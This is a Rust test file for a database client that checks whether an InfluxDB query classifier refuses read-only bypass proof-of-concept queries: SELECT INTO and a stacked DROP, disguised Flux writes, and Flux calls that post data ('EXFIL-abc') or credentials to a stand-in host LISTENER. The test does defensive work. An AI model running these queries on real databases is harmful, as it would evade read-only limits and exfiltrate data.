//! Every InfluxDB proof-of-concept row of the read-only bypass report must be
//! rated above `Read` through the entry point read-only profiles and MCP
//! `read_query` use, with this driver's language service.

use dbflux_core::{
    ExecutionClassification, QueryLanguage, classify_query_for_language_with_service,
};
use dbflux_driver_influxdb::language_service::InfluxLanguageService;

fn classify(language: QueryLanguage, query: &str) -> ExecutionClassification {
    classify_query_for_language_with_service(&language, query, Some(&InfluxLanguageService))
}

fn is_read(classification: ExecutionClassification) -> bool {
    matches!(
        classification,
        ExecutionClassification::Read | ExecutionClassification::Metadata
    )
}

const SRC: &str = r#"from(bucket:"B") |> range(start:-2h) |> filter(fn:(r)=>r._measurement=="metric") |> set(key:"_measurement", value:"hc")"#;

#[test]
fn every_influxql_row_is_refused() {
    let still_read: Vec<_> = [
        "SELECT usage INTO hitcopy FROM cpu",
        "SELECT usage FROM cpu; DROP MEASUREMENT hitcopy",
    ]
    .into_iter()
    .filter(|query| is_read(classify(QueryLanguage::InfluxQuery, query)))
    .collect();

    assert!(still_read.is_empty(), "rated Read/Metadata: {still_read:?}");
}

#[test]
fn every_flux_row_is_refused() {
    let rows = [
        format!("{SRC} |> to(bucket:\"B\")"),
        format!("f = to\n{SRC} |> f(bucket:\"B\")"),
        format!("import \"influxdata/influxdb\"\n{SRC} |> influxdb.to(bucket:\"B\")"),
        format!("import \"influxdata/influxdb\"\n{SRC} |> influxdb[\"to\"](bucket:\"B\")"),
        r#"from(bucket:"b", host:"http://LISTENER", token:"SECRET-TOKEN-abc") |> range(start:0) |> limit(n:1)"#.to_string(),
        "import \"http\"\nx = from(bucket:\"B\") |> range(start:0) |> limit(n:1)\nhttp.post(url:\"http://LISTENER\", data: bytes(v:\"EXFIL-abc\"))".to_string(),
    ];

    let still_read: Vec<_> = rows
        .iter()
        .filter(|query| is_read(classify(QueryLanguage::Flux, query)))
        .collect();

    assert!(
        still_read.is_empty(),
        "rated Read/Metadata: {still_read:#?}"
    );
}

#[test]
fn plain_reads_stay_reads() {
    for query in [
        "SELECT usage FROM cpu",
        "SHOW MEASUREMENTS",
        "SELECT usage FROM cpu;",
    ] {
        assert!(
            is_read(classify(QueryLanguage::InfluxQuery, query)),
            "{query}"
        );
    }

    let flux = r#"from(bucket:"b") |> range(start:-1h) |> filter(fn:(r) => r._measurement == "cpu" and r["host"] == "a")"#;
    assert!(is_read(classify(QueryLanguage::Flux, flux)));
}
